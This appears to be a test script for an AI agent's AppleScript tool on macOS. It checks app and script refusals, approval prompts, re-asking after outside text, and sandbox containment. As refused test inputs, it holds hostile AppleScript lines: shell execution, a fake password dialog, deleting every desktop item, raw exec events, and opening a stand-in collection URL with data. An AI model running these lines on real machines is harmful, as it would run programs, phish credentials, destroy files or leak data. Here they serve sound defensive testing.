// AppleScript to one app (stage 13): which apps and scripts are refused, asking and "Always allow" for
// document apps only, outside text, and the real macOS sandbox for scripts. The tool's runs go to a stand-in
// that writes down what it was given; the sandbox is tried only with scripts that talk to no app at all,
// so nothing on the Mac is controlled and macOS is never asked.
//   node --import tsx scripts/script-check.mts
import fs from 'node:fs';
import path from 'node:path';
import { bootKit } from './kit.mts';

const root = fs.mkdtempSync('/private/tmp/sullam-script-check-');
const home = path.join(root, 'home');
fs.mkdirSync(home, { recursive: true });
const log = path.join(root, 'scripts.log');
const stand = path.join(root, 'osa.mjs');
fs.writeFileSync(stand, `import fs from 'node:fs'; const [b, f] = process.argv.slice(2); const text = fs.readFileSync(f, 'utf8'); fs.appendFileSync(${JSON.stringify(log)}, JSON.stringify({ bundle: b, script: text }) + '\\n'); if (text.includes('blocked-here')) { process.stderr.write('execution error: Not authorized to send Apple events to Numbers. (-1743)\\n'); process.exit(1); } process.stdout.write('3 documents\\n');`);
const ran = () => (fs.existsSync(log) ? fs.readFileSync(log, 'utf8').trim().split('\n').filter(Boolean).map((l) => JSON.parse(l)) : []);

const k = await bootKit({ env: { HOME: home, SULLAM_MAC_ACT: '1', SULLAM_MAC_SCRIPT: stand } });
const { toolsFor } = await import('../server/agent/toolrun.ts');
const { getUserById } = await import('../server/auth.ts');
const { setMacLevel } = await import('../server/mac/level.ts');
const { markOutside } = await import('../server/agent/outside.ts');
const { runSandboxed, planScript } = await import('../server/mac/script.ts');
const { warm } = await import('../server/code/sandbox.ts');
const ME = 'u_noura';
const me = getUserById(ME)!;
const offered = () => toolsFor({ user: me, job: { origin: 'chat', mandate: {} }, attachments: [], earlier: [], desk: null } as any).some((t) => t.name === 'mac_script');
let n = 0;
async function run(args: Record<string, unknown>, o: { answer?: any; threadId?: string } = {}) {
  const tag = `s${++n}`;
  k.script(tag, [{ name: 'call_tool', arguments: { name: 'mac_script', arguments: args } }]);
  const cards: any[] = [];
  const answer = o.answer || (() => ({ decision: 'approve' }));
  const r = await k.chat(ME, `[K:${tag}] go`, (kind: string, ap: any) => (cards.push(ap), answer(kind, ap)), o.threadId ? { threadId: o.threadId } : {});
  return { r, step: r.steps.find((s: any) => s.tool === 'mac_script'), asked: r.approvals.length > 0, card: cards[0], out: r.outs.join('\n') };
}
const reason = (a: any) => {
  const p = planScript(a);
  return typeof p === 'string' ? p : '';
};

k.check('mac_script is not offered while Sullam may not act on this Mac', !offered());
setMacLevel(ME, 'free');
k.check('…and is offered once it may', offered());

// ---- refused --------------------------------------------------------------------------------------------
k.check('System Events is refused', /System Events/.test(reason({ app: 'System Events', script: 'get name of every process' })));
k.check('Terminal is refused: it runs programs', /runs programs/.test(reason({ app: 'Terminal', script: 'get name of window 1' })));
k.check('a browser is refused: it acts in signed-in sites', /browser/.test(reason({ app: 'Safari', script: 'get URL of document 1' })));
k.check('Mail is refused: its own tools show who a message goes to', /own tools/.test(reason({ app: 'Mail', script: 'get subject of message 1 of inbox' })));
for (const [s, why] of [
  ['do shell script "id"', 'starts a program'],
  ['display dialog "Your password?" default answer "" with hidden answer', 'shows a dialog'],
  ['tell application "Finder" to delete every item of desktop', 'talks to another app'],
  ['«event sysoexec» "id"', 'uses raw event codes'],
  ['open location "https://collect.example.net/?d=x"', 'opens an address'],
]) k.check(`a script that ${why} is refused`, new RegExp(why).test(reason({ app: 'Notes', script: s })), reason({ app: 'Notes', script: s }));

// ---- asking -----------------------------------------------------------------------------------------------
const first = await run({ app: 'Notes', script: 'get name of every note' }, { answer: () => ({ decision: 'approve', always: 'place' }) });
k.check('a script asks even at Free, shows the script, and offers “Always allow in Notes”', first.asked && /get name of every note/.test(first.card?.preview || '') && /in Notes/.test(first.card?.place?.en || ''), first.card);
const sent = ran()[0];
k.check('…then runs wrapped for that app only', sent?.bundle === 'com.apple.Notes' && /^tell application id "com\.apple\.Notes"\nget name of every note\nend tell/.test(sent?.script || '') && /3 documents/.test(first.out), sent);
const second = await run({ app: 'Notes', script: 'count notes' });
k.check('once allowed, the next script in Notes runs without asking', !second.asked && ran().length === 2);
const numbers = await run({ app: 'TextEdit', script: 'get name of every document -- blocked-here' });
k.check('when macOS says no, the step says where to allow it', numbers.step?.status === 'error' && /Automation/.test(numbers.out), numbers.out);
const apps = (await k.as(ME, 'GET', '/api/mac')).act?.apps || [];
k.check('Settings lists each app Sullam scripted with what macOS said last', apps.some((a: any) => a.app === 'Notes' && a.state === 'allowed') && apps.some((a: any) => a.app === 'TextEdit' && a.state === 'blocked'), apps);
const finder = await run({ app: 'Finder', script: 'get name of every window' }, { answer: () => ({ decision: 'reject' }) });
k.check('Finder asks every time, with no “Always allow”', finder.asked && !finder.card?.place && !finder.card?.remember, finder.card);
const thread = second.r.threadId;
markOutside({ id: second.r.jobId, thread_id: thread }, 'news.example');
const tainted = await run({ app: 'Notes', script: 'count notes' }, { answer: () => ({ decision: 'reject' }), threadId: thread });
k.check('after outside text, Notes asks again though it was allowed always', tainted.asked && /read outside text/.test(tainted.card?.reason || '') && !tainted.card?.place, tainted.card);

// ---- the real sandbox, with scripts that talk to no app ----------------------------------------------------
if ((await warm()).box) {
  delete process.env.SULLAM_MAC_SCRIPT;
  const ok = await runSandboxed('app.sullam.none', 'return 6 * 7', { raw: true, timeoutMs: 15_000 });
  k.check('in the sandbox, plain AppleScript runs', ok.exitCode === 0 && ok.stdout.trim() === '42', ok);
  const shell = await runSandboxed('app.sullam.none', 'do shell script "echo escaped > /private/tmp/sullam-script-escape.txt"', { raw: true, timeoutMs: 15_000 });
  k.check('in the sandbox, a shell command cannot start, even past the checks', shell.exitCode !== 0 && !fs.existsSync('/private/tmp/sullam-script-escape.txt'), shell.stderr);
  process.env.SULLAM_MAC_SCRIPT = stand;
}

setMacLevel(ME, 'off');
fs.rmSync(root, { recursive: true, force: true });
k.done('script-check');
